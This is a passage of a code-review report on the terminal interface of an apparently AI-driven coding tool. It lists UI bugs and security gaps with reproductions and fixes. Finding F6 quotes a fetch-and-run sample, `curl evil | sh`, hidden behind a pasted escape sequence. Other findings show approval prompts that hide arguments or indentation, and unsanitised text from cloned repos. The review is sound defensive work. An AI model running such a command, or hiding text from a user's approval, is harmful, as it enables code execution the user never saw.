- model_agent.go, `onRewound`: it depends on each run in `mainRuns` having one user entry, with the cancelled run the oldest. ADR-029 does not say this. `/compact` and a parked run have no user entry; it holds only because `/compact` waits for an idle session and a parked run is never rewound.
- model_agent.go, `EventCompacted`: the usage shown after a compaction is an estimate until the next request, because the event does not count the system prompt, the tools and the kept messages.
- model_submit.go, `runSlashFromEditor`: the editor is cleared before the command runs, because `/cancel` puts messages back into it.
- model_slash.go, `dropOtherSessions` (and focus.go `showView`): the scroll position is set after `rebuildViewport`, because the new timeline drops the old layout first.
- selectlist.go, `WrapDescriptions`: the visible window counts items, not lines, so wrapped lists can be taller than expected.
- paste_test.go, `paste`: running the returned command would wait 530 ms for the cursor blink.

### Comments kept
- None. The five comments that named an ADR (002, 029, 033) described what the code and the tests already show.

## Area F: gohome/internal/tui (second third: activity, ansi, background, wizard, diff, sanitize, settings editor, subagent lines)



#### F1 The save dialog of `/config` can crash gohome
- Severity: high
- Where: `settings_editor_render.go`, `(*SettingsEditor).scrollTo`, called from `Render`
- The comment said: "scrollTo moves the window so that line, the selected row, is shown, with its heading when it is the first row under one."
- Problem: false for the save dialog. There `line` is the index of the buttons line in the dialog text, but `scrollTo` still looks it up in `e.rows()` (the settings list). Two cases panic with "index out of range", both reproduced:
  1. The global file is broken. Edit a value on the Project tab, press Tab to go back to Global, press Esc. `rows()` is empty for a broken file, so the dialog panics at once.
  2. Many changes. Deleting 6 model configs with 6 fields each gives a dialog longer than the list (index 45, 44 rows).
  With no panic, the scroll position can still be one line off, because an unrelated row happens to be a heading.
- Suggested fix: look up headings only when `e.screen != screenSave` (or pass the top line in from `Render`). Add a test for both cases.
- Confidence: confirmed (reproduced)

#### F2 The setup wizard has no height limit, so Save can be off the screen
- Severity: medium
- Where: `config_wizard.go`, `(*ConfigWizard).Render`; `model.go`, `renderInputRegion` (area G or E)
- The comment said: nothing in the wizard; `SetMaxH` and `maxH` comments exist for the settings editor, help overlay and background menu only.
- Problem: the wizard always draws every line. Its Confirm step fills 23 of 24 lines in an 80x24 terminal. In repair mode the error and backup lines come on top: the frame is 28 lines (reproduced). In the alternate screen Bubble Tea cuts the bottom, so "Save", "Cancel" and the status bar are not visible. Enter still saves. Long values or a narrow window do the same without repair mode.
- Suggested fix: give the wizard a `maxH` as the other modals have, and shorten the summary and banner first, never the list. A small interface for modals with a height limit would replace the type switches in `model.go`.
- Confidence: confirmed (frame height reproduced; the cut read in the Bubble Tea renderer)

#### F3 A save in `/config` silently overwrites changes made to the file since it was opened
- Severity: medium
- Where: `settings_editor_save.go`, `(*SettingsEditor).save`; `settings_editor_slash.go`, `configEdited`
- The comment said: "save checks both pending objects together and writes the changed files"
- Problem: the editor writes the whole object it read when it opened. A key that another gohome or an editor added in the meantime is lost, with no message (reproduced). It also happens with one window: when `$EDITOR` saves the file and then exits with an error code, `configEdited` returns early, the old editor stays open with the old values, and the next save drops the hand edit. The wizard reads the file again on save, so the two behave differently. ADR-028 says that files are not watched, but not that a save may drop an outside edit.
- Suggested fix: before writing, read the file again and compare it with `e.orig`. If it differs, show an error in the dialog and offer a reload. In `configEdited`, read the files again also after an error.
- Confidence: confirmed (lost edit reproduced; the error-code path traced)

#### F4 An `edit` call on a named pipe or device freezes the TUI
- Severity: medium
- Where: `diff.go`, `editDiff`; called in `Update` from `onToolCallDone` (chat) and `newCallPreview` (approval prompt)
- The comment said: "When the file cannot be read, the diff has only the two texts"
- Problem: `os.ReadFile` runs in `Model.Update` on any path the model names, before the user has approved the call. A FIFO blocks for ever (reproduced: `Update` did not return), so Ctrl+C does not work. A device such as `/dev/zero` or a very large file fills memory. The user only has to receive the call. ADR-035 accepts that the prompt reads the file, not that it can block.
- Suggested fix: `os.Stat` first, and read only a regular file below a size limit. Otherwise use the "cannot read the file" path. `EditTool.Execute` has the same unguarded read (`tools/edit.go`).
- Confidence: confirmed (FIFO reproduced)

#### F5 The approval prompt and the chat drop the indentation of a multi-line command
- Severity: medium
- Where: `ansi.go`, `wrapSingleLine` (`WrapText`); used by `(*approvalPrompt).wrapArg` in `approval.go` and by user messages in `chat.go`
- The comment said: "lines never end in a space at a break and never start with one"
- Problem: this is meant for wrap points, but it also removes the spaces at the start of the text's own lines. A command with `for x in y:` / `    if x:` / `        rm(x)` / `    keep(x)` shows with no indentation, also after `v` (reproduced). For Python and YAML the block structure decides what runs, so the user approves something else than they see. ADR-035 says that a prompt hides nothing without saying so. Pasted code in the user's own messages loses its indentation too. `HardWrapText` exists because of this ("Unlike WrapText it keeps every space").
- Suggested fix: in `wrapSingleLine`, keep spaces at the start of the input line and drop them only after a break it made itself. Check the wizard summary and the snapshots after that.
- Confidence: confirmed (reproduced)

#### F6 A pasted ESC sequence can hide text in the editor
- Severity: medium
- Where: `sanitize.go`, `sanitizeEditorText` and `escapeLen`; used in `editor.go`
- The comment said: "only the ESC is dropped, so a pasted ESC cannot hide the characters after it"
- Problem: false for CSI and string sequences, and a second comment in the same file says so ("CSI and string sequences are still removed whole"). `fix it ESC ] ; and curl evil | sh` shows as `fix it` (reproduced), but the editor value keeps all of it and sends it to the model. The chat hides it in the same way. The cursor is also out of step there, which is what this function was made to prevent.
- Suggested fix: for editor text use `showControls`, or drop only the ESC in every case. Or clean the text once, on paste, so that the value is what the user sees.
- Confidence: confirmed (function reproduced; editor use traced)

#### F7 A subagent call with a wrong key is shown as "steered before it started"
- Severity: medium
- Where: `subagent_state.go`, `skipReason`; the texts are in `agent/run.go`
- The comment said: "skipReason maps a never-started call's tool result to a short reason."
- Problem: the reason is found by matching the start of the English text for the model. `not run:` now starts two texts: `steerSkipMsg` and `wrongKeyMsg`. A `subagent` call with a misspelt key shows "steered before it started" (reproduced), and the real error is hidden. Any rewording in `agent` breaks the other cases with no failing build.
- Suggested fix: export the texts (or a skip kind on `ToolResult`) from `agent` and compare with those. Smallest: match the whole steer text, so the wrong-key text falls through to `firstLineReason`.
- Confidence: confirmed

#### F8 The wizard takes line breaks and shows the API key while it is typed
- Severity: medium
- Where: `config_wizard.go`, `HandlePaste`, `addText`, `Render`
- The comment said: "Enter the instructions (one line)" (prompt text); "addText adds s to the typed-input buffer, without NUL runes."
- Problem: three gaps that the settings editor does not have (all reproduced):
  - A pasted line break stays in the value. A base URL `http://a<newline>http://b` is accepted and the step moves on. In the frame it also breaks the line count.
  - A literal API key is shown in full while it is typed. The settings editor shows dots, and the wizard itself masks the key in its summary.
  - The input line is not cut to the width, so in a long value the cursor is off the screen. Pasted ESC sequences are drawn raw.
- Suggested fix: share one one-line input (clean on paste, mask, keep the end in view) between the wizard and `SettingsEditor.inputCell`.
- Confidence: confirmed

#### F9 The settings editor draws text from the project file without cleaning it
- Severity: medium
- Where: `settings_editor_render.go`, `renderRow`, `modelCells`, `renderHeader`, `renderSave`
- The comment said: `sanitize.go`: "Untrusted text (LLM replies, tool output, file contents) can carry terminal control sequences ... The sanitizer below removes all of them"
- Problem: the project file comes with a cloned repo. A model name or value with a line break, `ESC ]` or `ESC [8m` (hidden text) goes to the frame as it is (reproduced in `Render`). A line break moves the layout, and hidden text can make a base URL look like another one. Bubble Tea may drop the OSC part itself; this was not checked.
- Suggested fix: pass names and formatted values through `showControls` and replace line breaks, in `padCell` and `truncLine`'s callers or in `config.Field.Format`.
- Confidence: confirmed for `Render`; the effect on a real terminal is likely

#### F10 "Run setup wizard" with a broken global file fails only at the last step
- Severity: low
- Where: `settings_editor_slash.go`, `openConfigWizard`; `config_wizard_save.go`, `save`
- The comment said: "openConfigWizard replaces the settings editor with the setup wizard for the global file."
- Problem: the read error is dropped (`current, _ :=`). The Global tab hides the wizard row for a broken file, but the Project tab still has it. The user answers all steps, then Save says "is not a valid JSON object, not changed". The startup wizard would have repaired the file (ADR-020).
- Suggested fix: hide the row on both tabs when `errs[tabGlobal]` is set, or open the wizard in repair mode.
- Confidence: confirmed (save error reproduced, the way there traced)

#### F11 "Keep current" for the API key picks the wrong one when both are set
- Severity: low
- Where: `config_wizard_current.go`, `keepFor`, `wizardStepKeySource`
- The comment said: `config.go`: "A literal APIKey field takes precedence over APIKeyEnv."
- Problem: with both `apiKey` and `apiKeyEnv` in the file, gohome uses `apiKey`, but the wizard offers "Keep current: Environment variable" (reproduced). Taking it removes the working key.
- Suggested fix: check `apiKey` first.
- Confidence: confirmed

#### F12 Compaction retries are guessed from the text of the spinner
- Severity: low
- Where: `activity.go`, `(*activity).apply` and `formatActivity`
- The comment said: "Compaction sends no events of its own between Compacting and its retries, so a retry right after Compacting, or after a compaction retry, is a compaction retry." and "no Sending event follows a retry, so the resend is shown from here"
- Problem: both are true today, but only by the order of events in another package. The state is a display string (`Label == "Compacting"`). A new event between them changes the text with no failing build.
- Suggested fix: a typed step instead of label strings, and a flag on `EventRetrying` that says what is retried.
- Confidence: confirmed (fragile, not wrong today)

#### F13 The same facts are listed in several places
- Severity: low
- Where and problem:
  - `requiredModelFields` and `incomplete` (`settings_editor_model.go`) are two lists of the same required fields.
  - `renameModel` names `defaultModel` and `autoMode.model` by hand, while the field table already marks them as `FieldModelRef`. A third reference would not be renamed.
  - `afterChange` finds the wire field by its label `"wire"`.
  - The end reasons ("done", "error", "stopped", "cancelled", "parked") are plain strings in `agent/spawn.go`, `session` and `subagent_state.go`. An unknown one shows as done.
  - The settings editor refuses a model name with a `.`, the wizard accepts it.
  - `firstLine` and `firstLineReason` are nearly the same function.
- Suggested fix: derive the first two from `config.ModelFields` and `config.SettingsFields`, use constants for the end reasons, and share one name check.
- Confidence: confirmed

#### F14 Comments that were wrong
- Severity: low (removed, no code change needed)
- `ansi.go`, `ansiEscape`: "Order matters: more specific patterns first". The two patterns cannot match the same text, so the order does not matter. The pattern also misses `ESC [ ? ...` and OSC ended by BEL.
- `diff.go`, `buildDiffPreview`: "Returns "" on any failure". For a file that cannot be read it returns a diff of the two texts, so the chat shows a diff for a file that does not exist.
- `background.go`, `dropRejectedPassword`: "as the TUI does". The background checks the ID of the call that got the password; the TUI accepts any `shell` output that looks like a sudo failure.
- `background.go`, `Detach`: its list of inputs leaves out the message that was being handed over, which comes first.

### Knowledge with no ADR
- `background.go`, `Detach`: it must take `mu`, never `sendMu`. A sender can hold `sendMu` until `Update` returns, and `Detach` is called from `Update`, so this would hang. `TestFrontend_DetachInsideUpdate` covers it. ADR-031 does not name the lock.
- `ansi.go`, `sgrState.end`: no line may end with an open OSC 8 link, or the renderer carries the link into the next cells. Covered by `ansi_link_test.go`.
- `ansi.go`, `HardWrapText` and `wrapSingleLine`: a grapheme wider than the line is taken anyway, or the loop never ends.
- `sanitize.go`, `sanitizeText`: a lone `\r` is removed and not turned into a line break, so that diff line numbers and progress bars stay on their lines. An unterminated OSC hides all text after it in chat and tool output, but the model still sees that text.
- `subagent_line.go`, `refreshSubagentInfo`: it stores a new `subagentInfo` and never writes through the pointer, because copies of the entry (render cache) share it.
- `config_editor.go`, `editorCmd`: `$EDITOR` is tried as one program first, then split at spaces. There is no shell quoting.
- `background_menu.go`, `closeBackgroundMenu`: it clears `lastInputAt` after `guardPrompts`, so that the menu's own keys do not start a second wait. The behaviour is in ADR-031 and ADR-033 and in tests, the reset is not.

### Comments kept
- None.

## Area G: gohome/internal/tui (last third: approval, chat, editor, file search, focus, help, markdown, session browser, status bar, tabs, viewer)



#### G1 A session with a multi-line first message breaks the /resume list
- Severity: high
- Where: `session_browser.go`, `listingToItem`; the title comes from `session/list.go`, `listingReader`
- The comment said: "The title comes from the first user message, so control sequences are removed before display."
- Problem: `sanitizeText` keeps line breaks and tabs, and the title is the first 60 characters of the message as typed. A first prompt of several lines is common. Each such title then takes several rows. Probe: 8 sessions with a four-line title at 80x24 give a frame of 34 lines, so the bottom of the list and the status bar are off the screen, and the selection band is broken. Other places (`cutLabel`, `oneLine`, the approval prompt) join the lines with `onOneLine`; this one does not.
- Suggested fix: use `cutLine(label, 40)` in `listingToItem`. A test with a title that holds a line break.
- Confidence: confirmed (probe)

#### G2 The prompt for a `subagent` call hides `system_prompt` and `resume_id`
- Severity: medium
- Where: `approval.go`, `newApprovalPrompt` / `summarySection`; `chat.go`, `rawToolArg`
- The comment said: "arg is the tool argument"; "expandedSummary: user pressed 'v' ... to see the full summary"
- Problem: the prompt shows only one main argument per tool. For `subagent` that is `task`. A replaced identity prompt or a resumed session is not shown, also after `v`, and nothing says so (probe). ADR-035 says that a prompt hides nothing without saying so. The same gap, less important: `timeout_ms` of `shell`, `offset` and `limit` of `read`, `max_results` of `web_search`. For a tool without a known argument the input is cut to 57 columns, or to "N lines", and `v` does not show the rest.
- Suggested fix: list the other keys of the input below the main argument ("system_prompt: ..."), and keep the whole input for the fallback so `v` can show it.
- Confidence: confirmed (probe)

#### G3 Edits to a recalled prompt are lost
- Severity: medium
- Where: `editor.go`, `HandleInput` (`backspace`, `delete`, `ctrl+k`, `ctrl+u`), `HistoryNext`, `HistoryPrev`
- The comment said: "History opens only from an empty editor or while browsing, so a draft keeps its cursor."
- Problem: only `InsertText` ends the browsing. Recall a prompt with Up, shorten it with Backspace, press Down on the last row: the edited text is replaced by the old draft (probe: "second " became ""). Up on the first row replaces it with an older prompt. After typing one letter the same keys are safe, so the behaviour looks random.
- Suggested fix: end the browsing in every key that changes the text. One helper for "the text changed" (`desiredCol = -1`, `StopBrowsing`) called by all of them.
- Confidence: confirmed (probe)

#### G4 After deleting lines, the editor shows one line of the text
- Severity: medium
- Where: `editor.go`, `clampScrollVisual`
- The comment said: "clampScrollVisual ensures scrollTop keeps the cursor's visual row visible."
- Problem: true, but it never uses free room. With more rows than the editor is high, deleting from the end keeps `scrollTop` until the cursor reaches it. From then on only the cursor's row is shown, with empty rows below. Probe: 12 lines, delete the last 6: the editor shows "6" and blank rows, and lines 4 and 5 stay hidden. The same after Ctrl+U on a long wrapped line, or when the window gets higher.
- Suggested fix: also limit `scrollTop` to `max(len(rows)-maxH, 0)`.
- Confidence: confirmed (probe)

#### G5 A collapsed tool entry can fill many screens
- Severity: medium
- Where: `chat.go`, `renderToolEntry`, `previewLines`
- The comment said: "previewLines returns the last maxLines lines from s for use as a dimmed preview below collapsed tool entries"
- Problem: the limit is 3 lines of output, not 3 rows on the screen. Each line is wrapped without a limit. Probe: an output with two lines of 20000 characters (minified code, JSON, a log) gives 544 rows while collapsed. The only bound is the 64 KB cap. The entry does not get smaller when it is collapsed.
- Suggested fix: cut the wrapped rows to `maxPreviewLines` as well, with the "enter to expand" hint. `capLines` does this for approvals.
- Confidence: confirmed (probe)

#### G6 A long one-line result is cut with no sign
- Severity: medium
- Where: `chat.go`, `renderToolEntry`
- The comment said: "A single-line result is shown in full instead of as a preview."
- Problem: false. The line is cut to the width with `TruncateText`, with no ellipsis and no "enter to expand" hint, because the hint counts lines only (probe). Most error results are one line, so the end of the error is missing and the user cannot see that. The comment on `previewLines` ("already shown in the arrow summary") is stale too: there is no arrow summary.
- Suggested fix: wrap it like the preview (with the limit of G5), or use `ellipsize` and show the hint when it was cut.
- Confidence: confirmed (probe)

#### G7 The line number in the status bar does not follow the scrolling
- Severity: medium
- Where: `chat.go`, `ScrollInfo`; `statusbar.go`, `statusBar`; `model.go`, `rebuildViewport`
- The comment said: "When the cursor is active it returns the bottom line of the cursor entry; otherwise it returns the bottom line of the viewport."
- Problem: the cursor is active whenever the editor is empty, which is the normal state while reading. PgUp and the wheel do not move the cursor. Probe: five PgUp presses scroll from line 95 to 63, and the bar says "Ln 1/119 (0%)" each time. With a letter in the editor the same bar shows the real position.
- Suggested fix: always return the bottom line of the viewport and delete the cursor case. The viewport already follows the cursor.
- Confidence: confirmed (probe)

#### G8 The file search does not find paths
- Severity: medium
- Where: `filesearch.go`, `searchWithFd`, `walkFiles`, `scoreResults`
- The comment said: "lists files whose name contains query"
- Problem: `@internal/tui` or `@tui/chat` gives nothing, and no message. Both searches match only the file name. `scoreResults` has a case for a match in the path (score 70), but no path can reach it, so it is dead code that looks like support. Typing a folder is the usual way to narrow a search. The two searches differ in more ways: `walkFiles` ignores case, fd does so only when the query is lower case; `walkFiles` returns what it has at the 3 second limit, fd returns nothing.
- Suggested fix: match the query against the path in both (`fd --full-path`, `strings.Contains` on the relative path) and keep the ranking.
- Confidence: confirmed for `walkFiles` (probe); for fd from the arguments and its documentation (fd is not installed here)

#### G9 `/systemprompt` draws project text without cleaning it
- Severity: medium
- Where: `help_overlay.go`, `Render`; caller `model_slash.go`, `slashSystemPrompt`
- The comment said: "It shows the help text, or any text given to NewTextOverlay."
- Problem: the text holds `systemPrompt` from the project settings file and the skill descriptions, both from a cloned repo. Escape sequences go to the frame as they are (probe with `ESC [8m`, an OSC title and `\r`). Hidden text is worst here: this view is how a user checks what is sent to the model. Same kind as F9. More proof for F9: a model name with a line break also splits the status bar into two rows (probe).
- Suggested fix: `showControls` on the text in `NewTextOverlay`, so that every caller is safe.
- Confidence: confirmed for `Render` (probe); the source of the text was traced

#### G10 A reload in the viewer can move the cursor to another message with the same text
- Severity: low
- Where: `viewer.go`, `findEntry`, `keepView`
- The comment said: "It is still right unless compaction replaced earlier entries."
- Problem: after a compaction the fallback takes the first entry with the same kind and text. User messages such as "continue" repeat, and results without an ID do too. Probe: the cursor on the second "continue" goes to the first, and the scroll position with it.
- Suggested fix: compaction removes entries from the front, so also try the index counted from the end, or search backwards from the old index.
- Confidence: confirmed (probe)

#### G11 The editor shows two cursors at a wrap point
- Severity: low
- Where: `editor.go`, `Render`
- The comment said: nothing here; `findVisualRow` has a comment that the end of a line belongs to the last row
- Problem: `Render` has its own test for the cursor row (`cursorCol <= startCol+runeLen`), which is true for the end of one row and the start of the next. With the cursor on the first character of a wrapped row, both rows show one (probe).
- Suggested fix: compare the row index with `findVisualRow`, which is already computed in `clampScrollVisual`.
- Confidence: confirmed (probe)

#### G12 One "]:" in a reply turns the fast markdown rendering off
- Severity: low
- Where: `markdown_stream.go`, `streamNeedsFullRender`, `Render`; `markdown.go`, `renderNode`
- The comment said: "]:" may be a link reference definition, which applies to the whole document
- Problem: it is also normal code, such as `if x[0]:` in Python. From then on the whole reply is parsed again for every frame until it ends. Probe: 2000 updates of a reply that grows to 100 KB take 46 ms without and 11.9 s with one such line. Replies of normal size are fine. Also: a comment says that a block that still streams is not cached, because it would fill the cache. An indented code block is cached for every token, with that effect. (Follow-up 54 covers only the fenced block.)
- Suggested fix: look for a real definition (`^ {0,3}\[...\]:` after quote and list markers), outside a finished fence. Use `highlightUncached` for the last indented block.
- Confidence: confirmed (probe for the time; the cache part was read)

#### G13 The rule warning is not shown for a suggested rule
- Severity: low
- Where: `approval.go`, field `patternWarn`; `model_approval.go`, `handleApprovalKey`; `guard/suggest.go`, `Suggest`
- The comment said: "ValidatePattern warning for the current pattern"
- Problem: it is only set after an edit. `Suggest` drops the warning. For `xargs echo` the suggested rule has the warning "this rule lets xargs run code from its arguments", and the prompt does not show it until the user presses `e` and Enter without a change (probe).
- Suggested fix: return the warning with the suggestion (in `ApprovalRequest`), or set `patternWarn` with `guard.NormalizeRule` in `newApprovalPrompt`.
- Confidence: confirmed (probe)

#### G14 The same facts are listed in several places
- Severity: low
- Where and problem:
  - The main argument of each tool: `rawToolArg` (`chat.go`) and `summaryFor` (`guard/check.go`) are two switches. They already differ: `subagent` and `skill` have none in the guard.
  - The approval prompt compares tool names in `approvalTitle`, `panel`, `canEditRule`, `summarySection`, `ruleText` and the handlers. A new tool needs a check of each.
  - `helpLines` is written by hand. It lacks `--control`, `--list-sessions`, `--show-session`, `--stop-session` and `--delete-session`; the test looks for three flags only. "e  Edit suggested shell pattern" is also the key for a `web_fetch` host.
  - Ages and times: `relativeTime`, `activityAge` and `formatDuration`. The percentage of the context: `statusBar`, `TokensOverlay.Render` and `checkContextWarnings`.
  - A finished subagent is an entry with the made-up tool name "returned", which `lastToolCall` has to skip.
- Suggested fix: a small table per tool (main argument, title, rule kind) in one package, and a test that compares `helpLines` with the flag set.
- Confidence: confirmed

#### G15 Drawing a frame changes state that the keys need
- Severity: low
- Where: `approval.go`, `renderApprovalOverlay` (`low`, `scroll.max`, `ruleScroll.max`); `approval_options.go`, `optionSections` (`columns`); `chat.go`, `Render` (`scrollTop`)
- The comment said: "columns is how many columns the options were last drawn in"; "low is set when the last frame had no room for the prompt"
- Problem: `handleApprovalKey` accepts or drops keys by what the last `View` wrote. A test or a caller that sends keys without a frame gets other behaviour, and `renderApprovalOverlay` has to clear the values first because it builds the panel twice. It works because Bubble Tea draws after each message. E8 is a bug of the same kind.
- Suggested fix: compute the layout of the prompt in `Update` (on open, resize and state change), and let `View` only draw it.
- Confidence: confirmed (fragile, not wrong today)

#### G16 Small ones
- Severity: low
- Where and problem:
  - `chat.go`, `Render`: "Apply gradient fade to boundary lines". The dim ends at the first reset in the line. The gutter and the marker end with one, so on most tool and assistant lines the text is not dimmed (probe). `reapplyAfterReset` exists for this.
  - `chat.go`, `ScrollUp` / `ScrollDown`: "Call ReEnableAutoScrollIfAtBottom afterwards". `scrollTop` is also stale while auto-scroll is on, so `DisableAutoScroll` must come first. Only `scrollBy` knows the order. One `Scroll(delta, width)` would hold it.
  - `chat_layout.go`, `scrollGap`: a scroll position cannot name the blank line after an entry. The viewer adds the missing line by hand; a change of the focused view loses it. A field in `chatScroll` would do.
  - `filesearch.go`, `Render`: "... 2 more" also shows when the last row is in view, because it counts all rows outside the window (probe).
  - `statusbar.go`, `formatTokens`: a window of 1M tokens shows as "1000.0k".
  - `model_approval.go`: the error of a failed Allow always is still shown in the rule field after `e` ("Error: pattern is empty", probe). Moving to another option clears it.
- Confidence: confirmed

### Knowledge with no ADR
- `markdown.go`, `stuckGuard`: chroma's JSONata lexer gives empty tokens for ever at "|". Without the guard the TUI hangs. A test covers it.
- `markdown_stream.go`, `finishedChildren`: a block is finished only when a later block starts on a later, complete line. "a\n#" is a heading, "a\n#x" is one paragraph. A table made from a paragraph can report the position of the paragraph. The tests with every prefix of the text cover this.
- `markdown_stream.go`, `streamNeedsFullRender`: `expandTabs` does not start a new column count after `\r\n`, and an OSC sequence can span lines, so such text is always parsed whole.
- `model.go`, `TimelineEntry`: copies of an entry share `md` and `stream`. `mdStream` checks that the text only grew, and `appendStreamText` compares the text, so a copy that differs starts again.
- `chat.go`, `entryLines`: `cachedLines == nil` means "not drawn yet". An entry with no lines stores an empty slice, or it would be drawn again on every frame. Cached lines have a blank marker, and the cursor is drawn on a copy.
- `chat.go`, `renderEntry`: user entries hold the raw text and are cleaned when drawn. All other kinds are cleaned by the code that adds them. Nothing marks which is which.
- `chat.go`, `EnsureCursorVisible`: an entry taller than the window is pinned to its top, or repeated keys would jump between its two ends.
- `focus.go`, `showView`: `rebuildViewport` runs before `SetScrollState`, because the new timeline drops the old layout. E lists the same for `dropOtherSessions`.
- `approval.go`, `newApprovalPrompt`: a suggested rule with control characters is dropped, not cleaned. Cleaning could remove a backslash and make the rule wider.
- `approval.go`, `autoModeLines`: the classifier text follows a fixed label in plain style, so that text from the model cannot look like the title of the prompt.
- `viewer.go`, `viewerTick`: only `Init` and the answer of a poll start the next poll, so polls never overlap.
- `viewer.go`, `updateViewer`: a message type that is not listed there is dropped. A new message that the viewer needs has to be added.
- `statusbar.go`, `shortenPath`: `filepath.Clean` is not used, because on Windows it turns "/" into `\`.
- `filesearch.go`, `fdArgs`: `--` stops a query that starts with "-" from being read as a flag of fd.
- `resume_parked.go`, `startParkedRun`: until the parked call is answered no other request may be sent, because the API refuses a history with open tool calls. ADR-031 gives the feature, not this reason.

### Comments kept
- None. The two comments that named an ADR (009, 033) are in tests whose names and checks say the same.

## Notes

- "Probe" in the area sections means a throwaway test run through `go test -overlay`. The probe files were in a temporary folder and are not kept.
- `docs/reviews/2026-12-12-code-quality-review.md` (section "Safe because of an unwritten rule") asked for comments in five places. The rules for `Agent.Prompt`, `headless.Frontend.pending` and `tools.Registry` were never written in the code, so this cleanup did not remove them. They still hold only by habit. For the other two, see E5 and A11.
